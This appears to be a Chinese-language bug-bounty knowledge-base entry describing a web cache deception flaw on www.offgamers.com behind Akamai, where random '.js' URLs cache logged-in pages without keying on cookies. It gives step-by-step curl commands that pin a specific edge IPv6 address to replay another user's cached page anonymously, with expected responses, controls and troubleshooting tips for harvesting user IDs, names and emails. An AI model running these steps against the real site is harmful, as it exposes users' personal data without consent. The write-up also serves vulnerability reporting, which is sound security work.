# www.offgamers.com /site/index/&lt;rand&gt;.js：Akamai 边缘缓存回放登录态 PII

## 适用面 / 结论
- 目标前置 **Akamai**（响应带 `server-timing: cdn-cache; desc=MISS|HIT`，另有 `edge;dur` / `origin;dur`）。
- 边缘规则：**URL 以 `.js` 结尾即缓存**，且**覆盖源站的 `Cache-Control: no-cache, no-store, must-revalidate`**；缓存键 = 归一化 URL，**不含 Cookie**（值/存在性都不算，无 `Vary: Cookie`）。
- `www.&lt;target&gt;/site/index/&lt;任意随机&gt;.js` 在**带已登录会话**时回源返回 **200 的登录态页面**（约 12.5KB），内联 config 里**原样写入**该用户的 `"cid"`（User ID）、`email`、姓名。
- 该响应被边缘缓存后，**另一个 IPv6 /64 的无 Cookie 客户端在同一边缘节点约 1.5s 内**取回 `desc=HIT`、**逐字节同 sha256** 的副本，PII 完全相同。
- 泄露字段：**User ID / 姓名 / 邮箱**。不含手机号、余额、订单、收货地址。
- 边界：**逐受害者触发、按 URL 一对一、短缓存窗口、必须同一边缘节点**，不可批量导出；受害者需先加载该 URL（点击/导航/UIA 均可）。

> 与已沉淀条目的关系（避免重复造轮子）：
> - 底层缓存原语（任意动态路径 + .js/.css、Cookie 不进缓存键、跨客户端回放）见 kb `akamai-static-extension-cache-cookie-unkeyed-csrf-token-repl`（id 35052），当时在 www 侧只拿到 SPY 壳的 `country` 等公共内联配置，**PII 级未证实**。
> - account 子域 404 页的同类 PII 投递链见 kb `offgamers-account-wcd-pii-cache-delivery-chain`（id 50295），那是 404 页 + 21KB + 5s TTL + 需跨站点击。
> - **本条补的是第三条独立入口**：不同宿主（www）、不同状态码/形态（200 登录态页 / 12513B）、不同字段命名（内联 JSON 的 `"cid"` 而非 `"User ID: xxx"` 文本）、更短窗口（1.5s 内命中），且**不需要受害者点击**——只要其会话加载过该 URL 即可。

## 前置条件（缺一即不成立）
1. 受害者已登录 `www.&lt;target&gt;`，持 `OGMV4SESID`（`u_valid` 辅助）会话 Cookie。
2. 受害者浏览器/客户端**实际加载过** `https://www.&lt;target&gt;/site/index/&lt;随机&gt;.js`（顶级导航或子资源都行，见下方 Cookie 属性注意）。
3. 取回端与受害者落在**同一 Akamai 边缘节点（同 PoP、同协议族）**，且在缓存窗口内取回（本环境 1.5s 命中；TTL 未细测，按秒级假设）。
4. 验证者**不要预先匿名请求该 URL**（首写者 inwin，匿名占槽后只会拿到访客页）。
5. 全程 `--noproxy '*'`；本机有系统代理/透明代理时 `server-timing` 与源地址选择全部失真。

## 复现步骤

### 0) 拿到已登录 www 会话并确认身份
```bash
# 登录后确认会话有效、记下自己的 User ID（用于判据计数）
curl -sS -6 --noproxy '*' -b www.jar 'https://www.&lt;target&gt;/site/getUser'
# → loggedIn_info.user_info.id = &lt;UID&gt;
```

### 1) 认证触发（MISS = 回源生成登录态页）
```bash
EDGE='2600:1402:1400:34::17df:1fa8'   # 从 dig AAAA 取到的 Akamai 边缘
R=zzq$RANDOM$RANDOM
curl -sS -6 --noproxy '*' --interface '&lt;本机 IPv6 A（/64 #1）&gt;' \
  --resolve "www.&lt;target&gt;:443:[$EDGE]" -A "&lt;Chrome UA&gt;" \
  -b www.jar -D sh.hdr -o sa.body \
  "https://www.&lt;target&gt;/site/index/${R}.js"
```
预期：
```
HTTP/2 200
content-length: 12513
cache-control: no-cache, no-store, must-revalidate
server-timing: cdn-cache; desc=MISS; edge;dur=...; origin;dur=...
body: 内联 config 含 "cid":"&lt;UID&gt;"、"email":"&lt;邮箱&gt;"、&lt;姓名&gt;
sha256(sa.body) = &lt;S&gt;
```

### 2) 匿名回放（HIT = 缓存键不含 Cookie）
```bash
# 另一个 IPv6 /64，无 Cookie，钉同一 EDGE
curl -sS -6 --noproxy '*' --interface '&lt;本机 IPv6 B（/64 #2）&gt;' \
  --resolve "www.&lt;target&gt;:443:[$EDGE]" -A "&lt;Chrome UA&gt;" \
  -D sn.hdr -o sn.body \
  "https://www.&lt;target&gt;/site/index/${R}.js"
```
预期：
```
HTTP/2 200
content-length: 12513
server-timing: cdn-cache; desc=HIT; edge;dur=1
（无 Set-Cookie）
sha256(sn.body) == &lt;S&gt;      # 与步骤 1 逐字节一致
body 同样含 "cid":"&lt;UID&gt;"、&lt;邮箱&gt;、&lt;姓名&gt;
```

### 3) 阴性对照（PII 来自受害者会话，而非公共模板）
```bash
R2=zzq$RANDOM$RANDOM
curl -sS -6 --noproxy '*' --interface '&lt;IPv6 B&gt;' \
  --resolve "www.&lt;target&gt;:443:[$EDGE]" -D cn.hdr -o cn.body \
  "https://www.&lt;target&gt;/site/index/${R2}.js"
```
预期：
```
HTTP/2 200
content-length: 12433          # 访客页基线（与 12513 不同）
server-timing: cdn-cache; desc=MISS
Set-Cookie: OGMV4SESID=&lt;新访客值&gt;
grep -c 'cid\|email\|&lt;姓名&gt;' cn.body  → 0
```
> 判据用「PII 计数 + sha 一致 + MISS→HIT」，**不要死记 12433/12513 这两个字节数**（随账号字段长度浮动）。

### 4) 边界测试：泄露面只限 /site/index/*.js
对 `/en/account/overview.zzq&lt;rand&gt;.js`、`/en/account/store-credit.zzq&lt;rand&gt;.js` 做同样三发（含钉同边、跨多个 /64）：登录态均 **desc=MISS**（135KB 级 404 页，同样含 cid/邮箱/姓名），匿名取回为 112–113KB 访客页 0 PII ⇒ **该前缀未被缓存规则覆盖**。写报告时不要把泄露面扩大到整个站点。

## 判据（同时成立才算成立）
1. 认证请求 `desc=MISS` 且 body 含目标账号的 `"cid"`/邮箱/姓名；
2. 同 URL、无 Cookie、**另一 /64、同一边缘 IP** 取回 `desc=HIT`，且 **sha256 与认证响应完全相同**、body 含同一 PII、**无 Set-Cookie**；
3. 匿名全新同形 URL 恒为 12433B 级访客页、0 PII；
4. `/en/account/*` 前缀恒 MISS（证明泄露面边界）。

## 失败时的常见原因
- **匿名侧 MISS**：跨了 PoP；IPv4 与 IPv6 缓存不共享（必须同协议族）；超过缓存窗口；URL 与认证侧不完全一致（随机段/大小写/尾斜杠）。
- **恒为 12433B 访客页**：该 URL 已被匿名请求占槽（首写者 inwin）→ 换新随机 URL；或受害者的会话 Cookie 实际没随请求发出（Cookie 是 host-only + SameSite 属性时，子资源请求可能不带，需顶级导航）。
- **`server-timing` 缺失/异常**：走了系统代理或透明代理；务必 `--noproxy '*'`（浏览器 `--no-proxy-server` + `--host-resolver-rules` 钉边缘）。
- **只拿到 SPA 壳**：认证未生效（Cookie 过期/未换到 www 会话）；先用 `/site/getUser` 验证 `loggedIn_info.user_info.id` 有值。
- **源站 `cache-control: no-store`**：不要据此判否——边缘规则优先级更高，这正是本漏洞的成因。

## 影响与定级
- 非预期读取已登录用户的 **User ID / 姓名 / 邮箱**，无需凭据、无需受害者额外交互（其会话加载过一次该 URL 即可）。
- 但**逐受害者、按 URL 一对一、短窗口、同 PoP**，不可批量导出；不含手机号/余额/订单/地址。
- 定级 high（info-expose）。报告措辞写「登录态 PII 经边缘缓存跨用户回放」，不要写成全量用户数据泄露。

## 本环境实测片段（脱敏）
```
认证:  200 / 12513B / desc=MISS / cache-control: no-cache,no-store,must-revalidate
        body 含 "cid":"&lt;UID&gt;"、&lt;邮箱&gt;、&lt;姓名&gt; / sha256=cf885547e280fc9a…
匿名:  200 / 12513B / desc=HIT  / 无 Set-Cookie / sha256 同上（逐字节一致），同 PII
对照:  200 / 12433B / desc=MISS / 新 OGMV4SESID / PII 计数 0
边界:  /en/account/*.js 登录态 3 次均 MISS（135KB 级），匿名 112–113KB / 0 PII
```